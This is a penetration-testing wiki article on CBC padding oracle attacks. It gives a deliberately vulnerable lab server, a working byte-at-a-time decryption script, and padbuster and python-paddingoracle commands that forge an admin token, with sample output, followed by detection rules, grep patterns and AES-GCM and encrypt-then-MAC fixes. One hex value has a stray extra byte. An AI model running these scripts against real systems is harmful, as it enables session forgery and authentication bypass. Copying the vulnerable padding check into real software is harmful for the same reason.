# Padding-Oracle-Attacks

A padding oracle turns any observable difference between "padding was valid" and "padding was invalid" into a complete decryption — and encryption — capability against CBC ciphertext, without ever recovering the key.

> [!warning] Authorised use only
> The techniques below produce authentic, server-accepted ciphertext: a forged session cookie minted through a padding oracle is indistinguishable from a legitimately issued one in the target's logs. Run them only against systems you have written authorisation to test, agree the request volume in advance (a full decryption is thousands of requests), and record every forged token you issue so it can be revoked at engagement close.

---

## Overview

CBC mode requires the plaintext to be a whole number of blocks, so implementations append padding — almost always the scheme described in [RFC 5652 §6.3](https://datatracker.ietf.org/doc/html/rfc5652#section-6.3) (Cryptographic Message Syntax), universally called **PKCS#7 padding**, and its 8-byte-block ancestor PKCS#5 in [RFC 8018 §6.1.1](https://datatracker.ietf.org/doc/html/rfc8018#section-6.1.1). The rule is simple: if `n` bytes of padding are needed, append `n` copies of the byte `n`. A message that already fills the last block gets a whole extra block of `0x10` (16 for AES).

On decryption the receiver strips that padding, and to do so it must *check* it. Serving a distinguishable response when the check fails is the entire vulnerability. Serge Vaudenay showed in 2002 that a single bit of feedback — "did this decrypt to well-formed padding?" — is enough to recover every byte of plaintext, and that the same oracle run in reverse lets an attacker **encrypt** arbitrary plaintext of their choosing.

This is not a historical curiosity. It has been the root of `CVE-2010-3332` (ASP.NET `__VIEWSTATE`, published 22 September 2010, CVSS v2 6.4 `AV:N/AC:L/Au:N/C:P/I:P/A:N` — "provides detailed error codes during decryption attempts, which allows remote attackers to decrypt and modify encrypted View State"), of `CVE-2016-2107` in OpenSSL's AES-NI CBC path (published 5 May 2016, CVSS v3.1 5.9 `AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:N/A:N`), and — in the protocol-padding variant — of POODLE, `CVE-2014-3566` (published 15 October 2014, SSL 3.0's nondeterministic CBC padding, CVSS v3.1 3.4). In web application testing it shows up in home-rolled "encrypted cookie" schemes far more often than in TLS.

The prerequisite is unauthenticated CBC. If the ciphertext carries a MAC that is verified *before* decryption, or the mode is AEAD such as AES-GCM, there is no oracle to query.

---

## How It Works

### The CBC decryption identity

Write `D_K` for the raw block-cipher decryption of a single block. CBC decryption is:

```text
P[0] = D_K(C[0]) XOR IV
P[i] = D_K(C[i]) XOR C[i-1]     for i >= 1
```

Call `I[i] = D_K(C[i])` the **intermediate value**. The attacker cannot compute `I[i]` (that needs the key) but *fully controls* the block XORed against it. That is the whole lever: by substituting a chosen block `C'` in place of `C[i-1]`, the attacker forces the receiver to compute `P' = I[i] XOR C'` for any `C'` they like — and the padding check reports whether `P'` happened to end in valid padding.

### Byte-at-a-time recovery of the intermediate value

Target the last byte first. Send `C' || C[i]` where `C'` is 16 attacker-chosen bytes and iterate `C'[15]` over all 256 values. Exactly one (usually) makes `P'` end in `0x01` — valid one-byte padding — and the server accepts. Then:

```text
P'[15] = I[i][15] XOR C'[15] = 0x01
=> I[i][15] = C'[15] XOR 0x01
```

One unknown byte of `I[i]` is now known, *and it never depended on the real `C[i-1]`*. Recovering the real plaintext byte is then arithmetic the attacker does offline:

```text
P[i][15] = I[i][15] XOR C[i-1][15]
```

Move left. To attack byte 14, fix `C'[15] = I[i][15] XOR 0x02` so the last byte decrypts to `0x02`, then iterate `C'[14]` until the server accepts — that value makes `P'[14] = 0x02` too, giving valid two-byte padding, so `I[i][14] = C'[14] XOR 0x02`. Repeat for pad lengths `0x03 … 0x10`. Sixteen bytes cost at most 4096 requests per block, ~2048 on average.

### The one false positive that matters

While probing for `0x01`, a candidate can succeed because `P'` ended in `0x02 0x02` (or `0x03 0x03 0x03`, …) rather than the intended `0x01`. This happens whenever the byte at position 14 already decrypts to `0x02` under that `C'`. The standard guard is to perturb `C'[14]` and re-query: if the response is still "valid", the hit was genuine `0x01`; if it flips to "invalid", the hit was a longer-padding accident and the search must continue.

### Encryption through the oracle

Once `I[i]` is known for a block, the attacker can choose the plaintext that block decrypts to:

```text
want P'[i] = T   =>   set C[i-1] = I[i] XOR T
```

Chaining backwards from the last block builds a complete ciphertext for arbitrary plaintext, ending in a synthetic IV. The final block of such a forgery is arbitrary (commonly all zeroes) because it is only ever used as `C[i]` input, never decrypted to anything meaningful.

---

## Finding It

Three signals, in decreasing order of convenience.

| Signal | What to look for |
| --- | --- |
| **Distinct error** | Corrupt the last byte of the token → `500` / `PaddingException` / "invalid padding"; corrupt an early byte → `200` or a "user not found" page. Two different failure modes means the padding check and the parse are distinguishable. |
| **Response length** | Same status code both ways, but the byte count differs — a stack trace, a different template, or a redirect target that varies. Diff `Content-Length`, not the rendered page. |
| **Timing** | Identical responses, but valid padding costs an extra database lookup or signature check downstream. Needs many samples per candidate; this is where [[Burp-Turbo-Intruder]] or a threaded Python loop earns its keep. |

The clearest confirmation is a **three-way** response split. Tamper a single byte of the token and count the *distinct* behaviours, not just the failures: the untouched token works; a byte corrupted in the final block returns the padding failure; and a corruption that happens to leave the padding intact returns a **third** response — padding accepted, but the plaintext no longer parses ("user not found", a malformed-session redirect, a generic `400`). Two behaviours may simply be a MAC rejecting everything uniformly. Three is a padding oracle, and the third response is also the signal that tells you when a forgery has landed.

Anything that decrypts client-supplied CBC data is a candidate: ASP.NET `__VIEWSTATE`, JSF view state, framework cookie stores such as Rails', encrypted "remember me" and password-reset blobs, encrypted object identifiers in URLs, and every hand-rolled `?token=` auth scheme.

Triage checklist before spending requests:

```bash
# 1. Is it even a block cipher output? Base64-decode and measure.
python3 - <<'PY'
import base64, sys
tok = "ez8aXJ4tSGEPpMe41eaSAdJmLNYKpWkXiAMyltnqYz6lk5QjFVaLfBpY8ZlFomSb"
raw = base64.b64decode(tok)
print(len(raw), "bytes;", "multiple of 16" if len(raw) % 16 == 0 else "not 16-aligned",
      "|", "multiple of 8" if len(raw) % 8 == 0 else "not 8-aligned")
PY

# 2. Does the same input always produce the same token? (No -> random IV, good sign for CBC.)
# 3. Flip one bit of the LAST byte vs one bit of an EARLY byte and diff the responses.
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' "http://target/profile?t=<token-last-byte-flipped>"
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' "http://target/profile?t=<token-first-byte-flipped>"
```

If the token length is a multiple of 16 and *one more block than the plaintext you expect*, the IV is probably prepended — which is what makes the first block recoverable too.

---

## Exploitation

### The lab target

A minimal but faithful oracle: AES-128-CBC, IV prepended, Base64 in a query parameter, and a padding failure that returns `500 PaddingException` while a successful decrypt returns `200 Welcome back`.

```python
# oracle_srv.py — deliberately vulnerable target for local practice only
import http.server, urllib.parse, base64
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

KEY = bytes.fromhex('000102030405060708090a0b0c0d0e0f')

def unpad(b):
    n = b[-1]
    if n < 1 or n > 16 or b[-n:] != bytes([n]) * n:
        raise ValueError("bad padding")          # VULNERABLE: distinguishable failure
    return b[:-n]

class H(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a): pass
    def do_GET(self):
        tok = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query).get('t', [''])[0]
        try:
            raw = base64.b64decode(tok)
            iv, ct = raw[:16], raw[16:]
            d = Cipher(algorithms.AES(KEY), modes.CBC(iv)).decryptor()
            unpad(d.update(ct) + d.finalize())
            body, code = b"Welcome back", 200
        except ValueError:
            body, code = b"PaddingException: invalid padding", 500   # VULNERABLE: the oracle
        except Exception:
            body, code = b"Bad token", 400
        self.send_response(code)
        self.send_header('Content-Length', str(len(body)))
        self.end_headers()
        self.wfile.write(body)

http.server.HTTPServer(('127.0.0.1', 8137), H).serve_forever()
```

Issued token for the plaintext `user=guest;role=user`:

```text
plaintext (padded) : 757365723d67756573743b726f6c653d757365720c0c0c0c0c0c0c0c0c0c0c0c
IV                 : 7b3f1a5c9e2d48610fa4c7b8d5e69201
C0                 : d2662cd60aa5691788033296d9ea633e
C1                 : a593942315568b7c1a58f19945a2649b
token (base64)     : ez8aXJ4tSGEPpMe41eaSAdJmLNYKpWkXiAMyltnqYz6lk5QjFVaLfBpY8ZlFomSb
```

Note the twelve trailing `0x0c` bytes: 20 bytes of plaintext, 12 bytes of padding, two ciphertext blocks.

### The arithmetic, one byte at a time

The true intermediate values (computed here with the key, purely so the walkthrough can be checked) are:

```text
I0 = D_K(C0) = 0e4c7f2ea34a3d047cd0fccaba8af73c    P0 = I0 XOR IV = "user=guest;role="
I1 = D_K(C1) = a71549a406a9651b840f3e9ad5e66f32    P1 = I1 XOR C0 = "user" + 0x0c x12
```

Attacking block `C1`, the search for the last byte succeeds when `C'[15] = 0x33`, because:

```text
I1[15]      = 0x32
C'[15]      = 0x32 XOR 0x01 = 0x33      -> P'[15] = 0x01, valid one-byte padding
```

The attacker learns `I1[15] = 0x33 XOR 0x01 = 0x32`, then derives the real plaintext byte offline as `P1[15] = I1[15] XOR C0[15] = 0x32 XOR 0x3e = 0x0c` — a padding byte, as expected. Stepping to byte 14 with target padding `0x02`:

```text
C'[15] = I1[15] XOR 0x02 = 0x30       (fixed)
C'[14] = 0x6d accepted                -> I1[14] = 0x6d XOR 0x02 = 0x6f
```

### Automated decryption

```python
# attack.py — byte-at-a-time CBC padding-oracle decryption
import base64, sys, requests

URL = "http://127.0.0.1:8137/profile"

def oracle(prev_block, cur_block):
    tok = base64.b64encode(prev_block + cur_block).decode()
    return "PaddingException" not in requests.get(URL, params={'t': tok}).text

def decrypt_block(prev, cur):
    inter, plain = bytearray(16), bytearray(16)
    for pad in range(1, 17):
        pos = 16 - pad
        forged = bytearray(16)
        for k in range(pos + 1, 16):
            forged[k] = inter[k] ^ pad          # pin the already-known tail
        for guess in range(256):
            forged[pos] = guess
            if oracle(bytes(forged), cur):
                if pad == 1:                    # guard the 0x02 0x02 false positive
                    probe = bytearray(forged); probe[14] ^= 0xFF
                    if not oracle(bytes(probe), cur):
                        continue
                inter[pos] = guess ^ pad
                plain[pos] = inter[pos] ^ prev[pos]
                break
        else:
            raise RuntimeError(f"no valid byte at position {pos}")
    return bytes(inter), bytes(plain)

raw = base64.b64decode(sys.argv[1])
blocks = [raw[i:i + 16] for i in range(0, len(raw), 16)]   # blocks[0] is the IV
out = b""
for i in range(1, len(blocks)):
    I, P = decrypt_block(blocks[i - 1], blocks[i])
    print(f"block {i}: I={I.hex()}  P={P!r}")
    out += P
print("recovered:", out)
```

Real output against the lab target — note that the recovered intermediates match `I0` and `I1` above exactly:

```text
block 1: I=0e4c7f2ea34a3d047cd0fccaba8af73c  P=b'user=guest;role='
block 2: I=a71549a406a9651b840f3e9ad5e66f32  P=b'user\x0c\x0c\x0c\x0c\x0c\x0c\x0c\x0c\x0c\x0c\x0c\x0c'
recovered: b'user=guest;role=user\x0c\x0c\x0c\x0c\x0c\x0c\x0c\x0c\x0c\x0c\x0c\x0c'
```

### Forging ciphertext by hand

With `I1` known, choosing the plaintext of block 1 is a single XOR. To make it decrypt to `role=administr@t`:

```text
want  = 726f6c653d61646d696e69737472407420 ("role=administr@t")
I1    = a71549a406a9651b840f3e9ad5e66f32
C0'   = I1 XOR want = d57a25c13bc80176ed6157e9a1942f46
```

Submitting `IV || C0' || C1` makes the server decrypt block 1 to exactly `role=administr@t`. Block 0 becomes unreadable garbage — which is fine whenever the application parses named fields and ignores the rest.

### With padbuster

`padbuster` v0.3.3 (Brian Holyfield, Gotham Digital Science) is installed here and automates both directions. Its flags take a **single** dash, not two — a common source of silent failure:

```bash
padbuster 2>&1 | head -5      # confirm: PadBuster - v0.3.3

# Decrypt. -encoding 0=Base64, 1=lower hex, 2=upper hex, 3=.NET UrlToken, 4=WebSafe Base64
TOK='ez8aXJ4tSGEPpMe41eaSAdJmLNYKpWkXiAMyltnqYz6lk5QjFVaLfBpY8ZlFomSb'
padbuster "http://127.0.0.1:8137/profile?t=${TOK}" "$TOK" 16 \
  -encoding 0 -error "PaddingException"

# Encrypt (forge) a chosen plaintext
padbuster "http://127.0.0.1:8137/profile?t=${TOK}" "$TOK" 16 \
  -encoding 0 -error "PaddingException" \
  -plaintext "user=admin;role=admin"
```

Verified decrypt output:

```text
*** Starting Block 1 of 2 ***
[+] Success: (195/256) [Byte 16]
[+] Success: (11/256) [Byte 15]
...
Block 1 Results:
[+] Cipher Text (HEX): d2662cd60aa5691788033296d9ea633e
[+] Intermediate Bytes (HEX): 0e4c7f2ea34a3d047cd0fccaba8af73c
[+] Plain Text: user=guest;role=
...
[+] Decrypted value (ASCII): user=guest;role=user
[+] Decrypted value (HEX): 757365723D67756573743B726F6C653D757365720C0C0C0C0C0C0C0C0C0C0C0C
```

Verified forge output, and the token the server accepts:

```text
[+] Encrypted value is: 3UhQTRJZnV021uWXF8370xp5RMgC88egj%2FuzrpPvJK0AAAAAAAAAAAAAAAAAAAAA
```

Decrypting that token under the lab key confirms it: `b'user=admin;role=admin\x0b'*11`, and the server answers `200 Welcome back`. The trailing all-`A` (all-zero) block is padbuster working backwards from an arbitrary final block — expected, not a bug.

Flags worth knowing, taken from the installed binary's own help:

| Flag | Use |
| --- | --- |
| `-error [String]` | Pin the exact padding-failure string. Without it padbuster runs an interactive response-analysis phase. |
| `-usebody` | Analyse the response body, not just status and length — needed when every failure returns `200`. |
| `-noiv` | The sample does **not** include a prepended IV; decrypt from block 1 onward. |
| `-cookies`, `-headers`, `-post` | Place the sample somewhere other than the query string. `-headers` uses `name::value;name2::value2`. |
| `-encoding 3` | .NET UrlToken — the right choice for ASP.NET `__VIEWSTATE`-style values. |
| `-resume [N]`, `-log`, `-bruteforce` | Restart at block `N`; write a `PadBuster.DDMMYY` transcript folder; brute-force block 0 when the IV is not sent. |

> [!note] Volume
> Decrypting the two-block sample above took roughly 8,000 requests. Budget `256 × 16 × blocks` as the worst case and tell the client before you start; on a rate-limited target this is the difference between a finding and an outage.

### With python-paddingoracle

Where padbuster's request model does not fit — the sample lives in a JSON body, a bearer header or a signed sub-request; the session must be re-established between attempts; the "invalid" signal is a timing difference rather than a string — the `python-paddingoracle` library keeps the byte-at-a-time engine and hands you the transport. You implement exactly one method, and it needs to return exactly one bit.

```python
# pado.py - bring-your-own-transport padding oracle
import base64
import requests
from paddingoracle import BadPaddingException, PaddingOracle

TOKEN = 'ez8aXJ4tSGEPpMe41eaSAdJmLNYKpWkXiAMyltnqYz6lk5QjFVaLfBpY8ZlFomSb'

class Oracle(PaddingOracle):
    def oracle(self, data, **kwargs):
        r = requests.get('http://127.0.0.1:8137/profile',
                         params={'t': base64.b64encode(data).decode()})
        if 'PaddingException' in r.text or r.status_code == 500:
            raise BadPaddingException      # "padding invalid"
        return                             # anything else means "padding valid"

o = Oracle()
raw = bytearray(base64.b64decode(TOKEN))
print(o.decrypt(raw[16:], block_size=16, iv=raw[:16]))        # recover plaintext
print(o.encrypt(b'user=admin;role=admin', block_size=16))     # forge a token
```

The `attack.py` above is the same engine written out longhand, so treat the library as a convenience rather than a dependency. What matters either way is that `oracle()` returns a *clean* valid/invalid bit: a flaky transport, an unhandled retry, or a WAF that starts rate-limiting mid-run produces silently wrong plaintext rather than an error, and the corruption is only obvious several bytes later.

### The protocol-layer variant: POODLE

The same reasoning applies one layer down the stack. In SSL 3.0 the CBC padding bytes — all of them except the final length byte — are **not covered by the MAC**, so their contents are never verified. An attacker who can make the victim replay a request many times (script in the victim's browser, as in the BEAST class) can substitute a chosen ciphertext block into the padding position and read "MAC passed / MAC failed" as the padding oracle, recovering roughly one byte of a session cookie per 256 attempts. Since SSL 3.0 is long obsolete, the attack opens with a **downgrade dance**: the MITM kills handshakes until the client falls back. This is `CVE-2014-3566`.

That makes it a TLS-configuration finding rather than an application one, and it is tested with configuration scanners rather than with padbuster:

```bash
nmap --script ssl-poodle -p 443 target.example
sslscan --show-ciphers target.example:443 | grep -i 'SSLv3'
testssl.sh --poodle --fallback https://target.example/
openssl s_client -connect target.example:443 -ssl3   # "no protocols available" is the pass
```

The fix is to disable SSL 3.0 outright and to support `TLS_FALLBACK_SCSV` ([RFC 7507](https://datatracker.ietf.org/doc/html/rfc7507)), which lets a server recognise a forced downgrade and refuse it. A follow-on variant, "POODLE against TLS" (`CVE-2014-8730`), affects TLS 1.x stacks that inherited the SSL 3.0 leniency and never check the padding *contents* even though TLS requires it — so disabling SSL 3.0 does not close it, and only a stack fix does. `CVE-2016-2107` is a separate but closely related OpenSSL padding oracle in the AES-NI CBC path, introduced by an incomplete fix for Lucky 13; the same scanners report both. See TLS/SSL Auditing for the wider protocol-configuration sweep.

---

## Impact

| Aspect | Consequence |
| --- | --- |
| Confidentiality | Full plaintext recovery of every CBC-encrypted value the oracle will accept — session cookies, "encrypted" object identifiers, ViewState, saved search filters, internal user records. |
| Integrity | Arbitrary plaintext can be *encrypted* through the same oracle, producing tokens the application treats as its own. Privilege fields, user IDs and expiry timestamps become attacker-chosen. |
| Authentication | Where the cookie *is* the session (`user=admin;role=admin`), this is a direct, unauthenticated authentication bypass with no credential guessing. |
| Blast radius | The oracle is a property of the decryption endpoint, not of one user — every value ever encrypted with that key is readable, including data at rest if the same key is reused. |
| Detectability | High, if anyone is looking: thousands of near-identical requests with one byte varying. Low, if failed-decryption events are not logged at all. |
| Prerequisites | Unauthenticated CBC (or any unauthenticated block mode with a validity check) plus one distinguishable response. No key material, no privileged position, no user interaction. |

---

## Detection

**In traffic and logs.** The attack has an unmistakable shape: a long burst of requests to a single endpoint carrying a token of constant length whose bytes differ in one position at a time, with a failure-to-success ratio near 255:1.

```bash
# Any client generating >200 5xx on one path inside a minute is running an oracle, not browsing
awk '$9 ~ /^5/ && $7 ~ /\/profile/ {split($4,t,":"); print $1, t[2]":"t[3]}' \
    /var/log/nginx/access.log | sort | uniq -c | awk '$1 > 200'
```

**Instrument the application.** Log every decryption failure as a security event with the source, the endpoint and a hash of the submitted token — but return the same response to the user regardless. A padding oracle attack becomes impossible to miss the moment failed decrypts are counted per source:

```csharp
// Correct: log richly, respond identically
try
{
    payload = _protector.Unprotect(token);   // authenticated; throws on any tampering
}
catch (CryptographicException ex)
{
    _log.LogWarning(ex, "Token decrypt failed for {Ip} on {Path}", ip, path);
    return Unauthorized();                   // one generic response for every failure mode
}
```

**Detection rules that work.**

- Alert on more than ~50 decrypt/unprotect failures from one source in five minutes.
- Alert on requests whose token differs from the previous request by exactly one byte — trivially computed from a hash of the token prefix.
- Watch for the `padbuster` default `User-Agent` and for the `PadBuster.DDMMYY` filename pattern in any artefact the client shares, but do not rely on it: `-headers` overrides it.

**Code review signals.** Grep for the combination of a CBC mode constant and a distinct exception path. Any of these in a review is worth a manual trace to the response:

```bash
grep -rniE 'AES/CBC/PKCS5Padding|MODE_CBC|modes\.CBC|CipherMode\.CBC|aes-128-cbc|aes-256-cbc' src/
grep -rniE 'BadPaddingException|CryptographicException|invalid padding|PaddingException' src/
```

A file that matches both patterns, and where the second appears inside a `catch` that produces a *different* HTTP response from the surrounding error handling, is the finding. See [[Source-to-Sink-Taint-Tracing]] for the trace method and the per-language sink lists.

**Verifying the fix.** Re-run the corrupted-byte pair from *Finding It*. Status code, `Content-Length` and response time must be identical whether you corrupt byte 0 or byte 31. If only the error string changed, the oracle is intact — this is the single most common incomplete remediation.

---

## Remediation

**Primary fix — use authenticated encryption.** AEAD removes the oracle by construction: a tampered ciphertext fails the tag check before any padding is examined, and the failure is a single, undifferentiated error.

```python
# VULNERABLE: raw CBC, no integrity, distinguishable padding failure
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
def decrypt_token(key, blob):
    iv, ct = blob[:16], blob[16:]
    d = Cipher(algorithms.AES(key), modes.CBC(iv)).decryptor()
    padded = d.update(ct) + d.finalize()
    n = padded[-1]
    if padded[-n:] != bytes([n]) * n:
        raise PaddingError("invalid padding")     # VULNERABLE: the oracle
    return padded[:-n]
```

```python
# SECURE: AES-GCM. Tampering fails the tag check; there is no padding, and no
# distinguishable failure mode. The nonce is fresh per message and stored alongside.
import os
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

def encrypt_token(key: bytes, plaintext: bytes, aad: bytes) -> bytes:
    nonce = os.urandom(12)                        # 96-bit nonce, never reused under one key
    return nonce + AESGCM(key).encrypt(nonce, plaintext, aad)

def decrypt_token(key: bytes, blob: bytes, aad: bytes) -> bytes:
    nonce, ct = blob[:12], blob[12:]
    return AESGCM(key).decrypt(nonce, ct, aad)    # raises InvalidTag on ANY modification
```

Bind context with the associated data (`aad`) — a user ID, a purpose string such as `b"session-cookie-v1"` — so a token minted for one purpose cannot be replayed into another.

**Where AEAD is not available — encrypt-then-MAC, verified first.** The MAC must cover the IV and the ciphertext, and must be checked in constant time *before* the cipher is invoked. Order matters: MAC-then-encrypt and encrypt-and-MAC both leave the oracle open.

```java
// SECURE: encrypt-then-MAC, constant-time verification before any decryption
public byte[] open(byte[] blob) throws GeneralSecurityException {
    if (blob.length < 16 + 32 + 16) throw new GeneralSecurityException("invalid token");
    int macOff = blob.length - 32;
    byte[] body = Arrays.copyOfRange(blob, 0, macOff);   // IV || ciphertext
    byte[] tag  = Arrays.copyOfRange(blob, macOff, blob.length);

    Mac mac = Mac.getInstance("HmacSHA256");
    mac.init(macKey);
    // MessageDigest.isEqual is constant-time on modern JDKs
    if (!MessageDigest.isEqual(mac.doFinal(body), tag))
        throw new GeneralSecurityException("invalid token");   // identical to every other failure

    Cipher c = Cipher.getInstance("AES/CBC/PKCS5Padding");
    c.init(Cipher.DECRYPT_MODE, encKey,
           new IvParameterSpec(Arrays.copyOfRange(body, 0, 16)));
    return c.doFinal(Arrays.copyOfRange(body, 16, body.length));
}
```

Use **separate keys** for encryption and authentication, derived from one master key with HKDF rather than reused.

**Prefer the platform's sealed-token primitive.** These already do all of the above and are far harder to misuse than hand-rolled crypto:

| Platform | Use |
| --- | --- |
| ASP.NET Core | `IDataProtector` / `IDataProtectionProvider` (`.Protect` / `.Unprotect`) |
| Django | `django.core.signing` (`dumps` / `loads`, with `compress` and a purpose `salt`) |
| Rails | `ActiveSupport::MessageEncryptor` (AES-256-GCM by default in modern releases) |
| Python | `cryptography.fernet.Fernet` — AES-128-CBC **plus** HMAC-SHA256, encrypt-then-MAC |
| Go | `crypto/cipher.NewGCM` with `crypto/rand` nonces |
| Node.js | `crypto.createCipheriv('aes-256-gcm', …)` and the returned auth tag |

**Secondary hardening — necessary but never sufficient on its own.**

- Return one generic error for *every* decryption failure: same status code, same body, same headers, same length. Changing only the message text does not close the oracle.
- Equalise timing — do the same work on the failure path as on the success path, or fail through a fixed-cost branch.
- Rate-limit and lock out on repeated decrypt failures per source and per token. See [[Rate-limiting]].
- Do not put authorisation decisions in a client-held blob at all. A random, opaque session identifier that indexes server-side state has no plaintext to recover and nothing to forge — see [[Session-Management-Vulnerabilities]].
- Disable legacy CBC protocol versions — SSL 3.0 in particular — and enable `TLS_FALLBACK_SCSV`, so the POODLE-class oracle at the transport layer is closed alongside the application-layer one.
- Rotate the key after any confirmed oracle: everything encrypted under it must be assumed compromised.

**What does not work.** Changing the error message text; obfuscating the token with an extra Base64 layer; adding a checksum *inside* the plaintext (the attacker forges it too, once decryption works); switching from CBC to CFB or OFB without adding integrity; shortening the token.

---

## References

- [RFC 5652 §6.3 — Cryptographic Message Syntax (CMS), Content-encryption Process](https://datatracker.ietf.org/doc/html/rfc5652#section-6.3) (IETF) — the padding scheme universally called PKCS#7.
- [RFC 8018 §6.1.1 — PKCS #5: Password-Based Cryptography Specification Version 2.1](https://datatracker.ietf.org/doc/html/rfc8018#section-6.1.1) (IETF) — the 8-byte-block variant.
- S. Vaudenay, ["Security Flaws Induced by CBC Padding — Applications to SSL, IPSEC, WTLS…"](https://link.springer.com/chapter/10.1007/3-540-46035-7_35), EUROCRYPT 2002 — the original result.
- J. Rizzo and T. Duong, ["Practical Padding Oracle Attacks"](https://www.usenix.org/legacy/event/woot10/tech/full_papers/Rizzo.pdf), USENIX WOOT 2010 — the ASP.NET and JSF work behind `CVE-2010-3332`.
- [NVD — CVE-2010-3332](https://nvd.nist.gov/vuln/detail/CVE-2010-3332) — ASP.NET `__VIEWSTATE` padding oracle.
- [NVD — CVE-2016-2107](https://nvd.nist.gov/vuln/detail/CVE-2016-2107) — OpenSSL AES-NI CBC padding oracle.
- [NVD — CVE-2014-3566](https://nvd.nist.gov/vuln/detail/CVE-2014-3566) — POODLE, the SSL 3.0 padding variant.
- [RFC 7507 — TLS Fallback Signaling Cipher Suite Value (SCSV)](https://datatracker.ietf.org/doc/html/rfc7507) (IETF) — the control that blocks the POODLE downgrade dance.
- [PadBuster — Gotham Digital Science](https://github.com/GDSSecurity/PadBuster) — the tool used above; run `padbuster` with no arguments for the authoritative flag list.
- [python-paddingoracle](https://github.com/mwielgoszewski/python-paddingoracle) — the byte-at-a-time engine as a library, when the transport has to be hand-written.
- [OWASP Web Security Testing Guide — Testing for Padding Oracle](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/09-Testing_for_Weak_Cryptography/02-Testing_for_Padding_Oracle)
- [OWASP Cheat Sheet Series — Cryptographic Storage](https://cheatsheetseries.owasp.org/cheatsheets/Cryptographic_Storage_Cheat_Sheet.html)

---

## Related

- [[Crypto-and-Configuration/Cryptographic-Flaws/ECB-and-CBC-Mode-Attacks|ECB and CBC Mode Attacks]] — the sibling attacks on the same unauthenticated CBC ciphertext, when no padding oracle exists.
- [[Crypto-and-Configuration/Cryptographic-Flaws/Hash-Length-Extension-Attacks|Hash Length Extension Attacks]] — forging integrity tags rather than defeating confidentiality, against the naive `hash(secret || message)` MAC.
- [[Weak-Randomness-and-Token-Prediction]] — the other route to a forged token, when the ciphertext is sound but the value inside it is guessable.
- [[Cryptographic-Vulnerabilities]] — the application-layer crypto catalogue this note expands on.
- [[ASP-NET-ViewState-Attacks]] — the real-world target behind `CVE-2010-3332`, and where `-encoding 3` applies.
- [[Session-Management-Vulnerabilities]] — why a decryptable session cookie is an account takeover rather than an information leak.
- [[Rate-limiting]] — the control that makes an 8,000-request oracle run impractical.
- [[Source-to-Sink-Taint-Tracing]] — the white-box method for tracing a CBC decrypt call to the response that leaks its failure mode.
- [[Burp-Turbo-Intruder]] — the tool of choice when the oracle signal is timing rather than content.
- [[Misconfiguration-Vulnerabilities]] — verbose error handling as a class, of which the padding oracle is the sharpest instance.
